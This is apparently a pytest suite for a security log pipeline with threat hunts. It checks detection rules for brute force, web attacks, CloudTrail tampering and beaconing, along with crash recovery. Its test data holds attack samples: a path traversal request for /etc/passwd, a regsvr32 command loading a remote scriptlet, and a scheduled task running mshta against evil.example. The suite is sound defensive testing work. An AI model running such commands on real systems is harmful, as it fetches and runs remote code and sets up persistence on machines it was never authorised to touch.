"""Runs logs from every source through the producer, the worker, the Parquet sink and the hunts, with Redis in memory."""
from __future__ import annotations

import itertools
import json
import runpy
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest.mock import MagicMock, Mock

import pyarrow.parquet as pq
import pytest
from conftest import ROOT, InMemoryRedis, entries, unfinished
from detection_engine.events import LogEvent
from detection_engine.windows import event_xml

from security_lake import consumer, producer
from security_lake.config import ALERT_STREAM, DLQ_STREAM, RAW_LOG_STREAM
from security_lake.hunt import ThreatHunter
from security_lake.sink import ParquetLakeSink

YEAR = datetime.now(timezone.utc).year  # syslog lines have no year, so the engine assumes this one
NOON = datetime(2026, 11, 27, 12, tzinfo=timezone.utc)

def cloudtrail(**fields) -> str:
    return json.dumps({
        "eventTime": "2026-11-27T11:00:00Z", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging",
        "sourceIPAddress": "203.0.113.5", "userIdentity": {"userName": "mallory"}, **fields,
    })

LINES = [
    *(f"Nov 27 10:15:{s:02d} web01 sshd[811]: Failed password for root from 198.51.100.7 port 4022 ssh2" for s in range(5)),
    '203.0.113.9 - - [27/Nov/2026:10:20:00 +0000] "GET /static/../../etc/passwd HTTP/1.1" 404 0 "-" "Mozilla/5.0"',
    cloudtrail(),
    event_xml(4688, NOON, {
        "SubjectUserName": "ann", "NewProcessName": r"C:\Windows\System32\whoami.exe",
        "CommandLine": "whoami /priv", "ParentProcessName": r"C:\Windows\System32\cmd.exe",
    }),
    "not a log line",
]

def test_alerts_and_dead_letters(client, run):
    run(LINES)
    alerts = {alert["rule"]: alert for alert in entries(client, ALERT_STREAM)}
    assert set(alerts) == {
        "brute-force", "web-attack", "cloud-sensitive-action", "sigma:proc_creation_win_whoami_priv_discovery",
    }
    assert alerts["brute-force"]["severity"] == "HIGH"
    assert json.loads(alerts["brute-force"]["techniques"]) == ["T1110"]
    assert [letter["raw_line"] for letter in entries(client, DLQ_STREAM)] == ["not a log line"]
    assert unfinished(client) == 0

def test_lake_layout(run):
    hunter = run(LINES)
    rows = hunter.run_sql("SELECT source, CAST(date AS VARCHAR) AS date, COUNT(*) AS n FROM security_events GROUP BY ALL ORDER BY source")
    assert rows.values.tolist() == [
        ["cloudtrail", "2026-11-27", 1], ["sshd", f"{YEAR}-11-27", 5], ["web", "2026-11-27", 1], ["windows", "2026-11-27", 1],
    ]
    process = hunter.run_kql('SecurityEvents | where source == "windows" | project process, parent, command_line')
    assert process.values.tolist() == [[r"C:\Windows\System32\whoami.exe", r"C:\Windows\System32\cmd.exe", "whoami /priv"]]

@pytest.mark.parametrize("lines", [LINES, LINES[:5]], ids=["all sources", "ssh only"])
def test_hunt_report(run, tmp_path, lines):
    run(lines).generate_hunt_report(ROOT / "hunts", tmp_path / "report.md")
    report = (tmp_path / "report.md").read_text(encoding="utf-8")
    assert report.count("## Hunt:") == len(list((ROOT / "hunts").iterdir()))
    assert ("mallory" in report) == (lines is LINES)

@pytest.mark.filterwarnings("ignore:.*found in sys.modules")
def test_hunting_an_empty_lake(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    with pytest.raises(SystemExit, match="No events in"):
        runpy.run_module("security_lake.hunt", run_name="__main__")

def test_odd_values_do_not_block_the_batch(client, run):
    odd_alert = cloudtrail(userIdentity={"userName": "\ud800"})
    hunter = run([odd_alert, *(cloudtrail(eventName="ListBuckets", userIdentity={"userName": name}) for name in (123, "eve"))])
    assert not entries(client, DLQ_STREAM)
    assert [alert["rule"] for alert in entries(client, ALERT_STREAM)] == ["cloud-sensitive-action"]
    assert sorted(hunter.run_sql('SELECT "user" FROM security_events')["user"]) == ["123", "?", "eve"]

@pytest.fixture
def crash(run, monkeypatch):
    """Runs the worker over some log lines until the given call of a method fails."""
    def crash(lines: list[str], owner: object, method: str, call: int = 1) -> None:
        original, calls = getattr(owner, method), itertools.count(1)

        def fail_once(*args, **kwargs):
            if next(calls) == call:
                raise OSError("crash")
            return original(*args, **kwargs)

        with monkeypatch.context() as patch, pytest.raises(OSError, match="crash"):
            patch.setattr(owner, method, fail_once)
            run(lines)
    return crash

@pytest.mark.parametrize(("owner", "method", "call"), [(pq, "write_table", 4), (Path, "replace", 3), (InMemoryRedis, "xack", 1)],
                         ids=["while writing the last file", "while renaming the files", "before acknowledging"])
def test_restart_after_a_crash(client, run, crash, tmp_path, owner, method, call):
    crash(LINES, owner, method, call)
    assert unfinished(client) == len(LINES)
    for file in tmp_path.rglob("*.parquet"):
        pq.read_table(file)  # A half-written file would break every hunt

    hunter = run(["not a log line either"])
    assert unfinished(client) == 0
    assert hunter.run_sql("SELECT source, COUNT(*) AS n FROM security_events GROUP BY ALL ORDER BY source").values.tolist() == [
        ["cloudtrail", 1], ["sshd", 5], ["web", 1], ["windows", 1],
    ]
    assert not list(tmp_path.rglob("*.tmp"))
    assert "not a log line either" in [letter["raw_line"] for letter in entries(client, DLQ_STREAM)]

def test_slow_restart_after_a_crash(run, crash, monkeypatch):
    """The batch must be written again as a whole. In two parts, the second would not replace its first copy."""
    lines = LINES[:1] * 100 + [cloudtrail()]  # The worker reads 100 messages at a time
    crash(lines, InMemoryRedis, "xack")
    monkeypatch.setattr(consumer, "FLUSH_INTERVAL_SEC", 0)
    assert len(run().run_sql("SELECT * FROM security_events")) == len(lines)

def test_restart_after_redis_dropped_unfinished_messages(client, run, crash):
    crash(LINES[:5], InMemoryRedis, "xack")  # All 5 events are on disk, but none is acknowledged
    client.xtrim(RAW_LOG_STREAM, maxlen=2, approximate=False)
    hunter = run()
    assert unfinished(client) == 0
    assert len(entries(client, DLQ_STREAM)) == 3
    assert set(hunter.run_sql("SELECT raw FROM security_events")["raw"]) == set(LINES[:5])

def test_evtx_file(client, run, tmp_path, monkeypatch, capsys):
    """python-evtx writes an event over several lines. It must arrive as one, and a damaged event must not stop the file."""
    script = event_xml(4688, NOON, {"NewProcessName": r"C:\cmd.exe", "CommandLine": "echo one\necho two"})
    damaged = Mock(xml=Mock(side_effect=KeyError(0)))
    evtx = MagicMock()
    evtx.return_value.__enter__.return_value.records.return_value = [damaged, Mock(xml=lambda: script.replace("><", ">\n<"))]
    monkeypatch.setattr(producer, "Evtx", evtx)
    file = tmp_path / "Security.EVTX"
    file.write_bytes(b"content")
    assert producer.stream_file_to_redis(file) == 1
    assert "Skipped 1 damaged" in capsys.readouterr().out
    assert run().run_sql("SELECT command_line FROM security_events").values.tolist() == [["echo one\necho two"]]

def test_events_the_engine_does_not_use(client, run):
    """They reach the lake with their basic fields, and raise no alerts."""
    def connection(minute: int) -> str:
        return event_xml(3, NOON.replace(minute=minute), {
            "User": r"CORP\ann", "Image": r"C:\evil.exe", "SourceIp": "10.0.0.5", "DestinationIp": "203.0.113.66",
        })

    hunter = run([
        *map(connection, range(6)),
        "Nov 27 10:15:00 web01 sshd[811]: Invalid user bob from 198.51.100.7",
        "Nov 27 10:15:00 web01 ../../../cron[9]: job started",
    ])
    assert not entries(client, ALERT_STREAM) and not entries(client, DLQ_STREAM)
    rows = hunter.run_sql('SELECT DISTINCT source, action, "user", process, dest_ip FROM security_events WHERE source = \'windows\'')
    assert rows.values.tolist() == [["windows", "other", "ann", r"C:\evil.exe", "203.0.113.66"]]
    messages = hunter.run_sql("SELECT source, detail->>'message' FROM security_events WHERE source <> 'windows' ORDER BY source")
    assert messages.values.tolist() == [["sshd", "Invalid user bob from 198.51.100.7"], ["syslog", "job started"]]

    beacons = hunter.run_sql((ROOT / "hunts" / "02_c2_beaconing.sql").read_text(encoding="utf-8"))
    assert beacons[["src_ip", "dest_ip", "avg_interval_sec", "jitter_sec"]].values.tolist() == [["10.0.0.5", "203.0.113.66", 60, 0]]
    assert hunter.run_sql((ROOT / "hunts" / "01_rare_processes.sql").read_text(encoding="utf-8")).empty  # Nothing was launched

@pytest.mark.parametrize(("program", "command", "rule"), [
    ("regsvr32.exe", "regsvr32.exe /u /s /i:http://pastebin.com/raw/x scrobj.dll", "sigma:proc_creation_win_regsvr32_network_pattern"),
    ("schtasks.exe", 'schtasks.exe /Create /sc MINUTE /MO 60 /TN x /TR "mshta.exe https://evil.example/x.txt" /F',
     "sigma:proc_creation_win_schtasks_susp_pattern"),
    ("regsvr32.exe", r"regsvr32.exe /s C:\Windows\System32\msxml3.dll", None),
    ("schtasks.exe", r"schtasks.exe /Create /sc DAILY /TN backup /TR C:\tools\backup.exe", None),
])
def test_remote_script_rules(client, run, program, command, rule):
    run([event_xml(4688, NOON, {"SubjectUserName": "ann", "NewProcessName": "C:\\Windows\\System32\\" + program, "CommandLine": command})])
    assert [alert["rule"] for alert in entries(client, ALERT_STREAM)] == ([rule] if rule else [])

def test_ssh_brute_force_hunt(run):
    def login(second: int, result: str, user: str, ip: str) -> str:
        return f"Nov 27 10:15:{second:02d} web01 sshd[811]: {result} password for {user} from {ip} port 4022 ssh2"

    hunter = run([
        *(login(s, "Failed", "root", "198.51.100.7") for s in range(6)),
        *(login(s, "Failed", f"user{s}", "198.51.100.8") for s in range(5)),
        login(9, "Accepted", "user1", "198.51.100.8"),
        login(1, "Accepted", "ann", "198.51.100.9"),  # Logged in first, so the failures after it guessed nothing
        "Nov 27 10:15:02 web01 sshd[811]: message repeated 5 times: [ Failed password for ann from 198.51.100.9 port 4022 ssh2]",
        login(1, "Failed", "bob", "198.51.100.10"),
        login(2, "Accepted", "bob", "198.51.100.10"),  # Just a typo
    ])
    found = hunter.run_sql((ROOT / "hunts" / "04_ssh_brute_force.sql").read_text(encoding="utf-8"))
    assert found[["src_ip", "failed_logins", "users_tried", "got_in_as"]].values.tolist() == [
        ["198.51.100.8", 5, 5, "user1"], ["198.51.100.7", 6, 1, ""], ["198.51.100.9", 5, 1, ""],
    ]

def test_cloudtrail_hunt_ignores_other_sources(tmp_path):
    sink = ParquetLakeSink(tmp_path)
    for source, event in [("cloudtrail", "StopLogging"), ("cloudtrail", "CreateAccessKey"), ("cloudtrail", "ListBuckets"),
                          ("cloudtrail", "CreateLoginProfile"), ("cloudtrail", "UpdateAccountPasswordPolicy"),
                          *(("web", event) for event in ("PutUserPolicy", "CreateAccessKey", "StopLogging", "DeleteTrail"))]:
        sink.add(LogEvent(NOON, source, "other", user=source, detail={"event": event}))
    sink.flush(batch_id="1-0")
    hunt = (ROOT / "hunts" / "03_cloudtrail_priv_esc.kql").read_text(encoding="utf-8")
    found = ThreatHunter(f"{tmp_path}/**/*.parquet").run_kql(hunt)
    assert sorted(found[["user", "event"]].values.tolist()) == [
        ["cloudtrail", "CreateAccessKey"], ["cloudtrail", "CreateLoginProfile"], ["cloudtrail", "StopLogging"]]

def test_beaconing_hunt_at_any_interval(tmp_path):
    offsets = [0.4, -1.1, 0.9, -0.6, 1.2, -0.8, 0.3, -0.5]  # Varies by about 0.8, so times 1 and 35 below
    intervals = {
        "203.0.113.1": [60 + offset for offset in offsets],
        "203.0.113.2": [3600 + 35 * offset for offset in offsets],
        "203.0.113.3": [4, 95, 7200, 31, 640, 12, 2900, 330],  # A person browsing
    }
    sink = ParquetLakeSink(tmp_path)
    for dest_ip, gaps in intervals.items():
        for seconds in itertools.accumulate(gaps, initial=0):
            sink.add(LogEvent(NOON + timedelta(seconds=seconds), "windows", "other", src_ip="10.0.0.5", detail={"dest_ip": dest_ip}))
    sink.flush(batch_id="1-0")
    hunt = (ROOT / "hunts" / "02_c2_beaconing.sql").read_text(encoding="utf-8")
    found = ThreatHunter(f"{tmp_path}/**/*.parquet").run_sql(hunt)
    assert sorted(found["dest_ip"]) == ["203.0.113.1", "203.0.113.2"]
    assert found["jitter_ratio"].is_monotonic_increasing

def test_beaconing_hunt_on_real_world_quirks(tmp_path):
    """Two logs that record the same connections don't hide a beacon, and Azure's own agents aren't reported as one."""
    sink = ParquetLakeSink(tmp_path)
    for n in range(8):
        for dest_ip, event_id, delay in [("203.0.113.1", 3, 0), ("203.0.113.1", 5156, 2), ("169.254.169.254", 3, 0), ("168.63.129.16", 3, 0)]:
            when = NOON + timedelta(seconds=5 * n + delay)
            sink.add(LogEvent(when, "windows", "other", src_ip="10.0.0.5", detail={"dest_ip": dest_ip, "event_id": event_id}))
    sink.flush(batch_id="1-0")
    hunt = (ROOT / "hunts" / "02_c2_beaconing.sql").read_text(encoding="utf-8")
    found = ThreatHunter(f"{tmp_path}/**/*.parquet").run_sql(hunt)
    assert found[["dest_ip", "total_connections", "avg_interval_sec"]].values.tolist() == [["203.0.113.1", 8, 5]]
